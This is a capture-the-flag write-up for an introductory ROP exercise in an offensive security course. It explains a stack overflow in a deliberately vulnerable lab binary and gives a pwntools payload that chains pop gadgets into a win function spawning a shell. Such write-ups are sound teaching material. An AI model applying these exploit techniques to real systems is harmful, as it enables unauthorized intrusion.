# Toolkit

**Category:** pwn / 3-register ROP chain · **Course:** Offensive Security (PoliTo)

## Challenge

The introductory ROP exercise of the lab: the binary ships its own `pop rdi/rsi/rdx; ret` gadgets and a `ret` gadget for alignment, and `win(a, b, c)` requires three specific 64-bit constants across three argument registers before it will `execve("/bin/sh")` via a raw syscall.

## Vulnerability

64-byte buffer, `read(..., 256)`, no canary — the point of the exercise is chaining gadgets, not finding the overflow.

## Exploitation

1. Pad to the return address (**72 bytes**).
2. Chain: `ret` (alignment) → `pop rdi; ret` + `a` → `pop rsi; ret` + `b` → `pop rdx; ret` + `c` → `win`.

As in `solve.py`:

```python
offset_rip = 72
a = 0x1111111111111111
b = 0x2222222222222222
c = 0x3333333333333333

payload = flat(
    b"A" * offset_rip,
    p64(elf.sym.ret_gadget),
    p64(elf.sym.pop_rdi_ret), p64(a),
    p64(elf.sym.pop_rsi_ret), p64(b),
    p64(elf.sym.pop_rdx_ret), p64(c),
    p64(elf.sym.win),
)
```

## Files

- `main.c` — challenge source
- `Makefile` — build recipe (`-fno-stack-protector -no-pie`: no canary, fixed load address)
- `toolkit` — compiled challenge binary
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
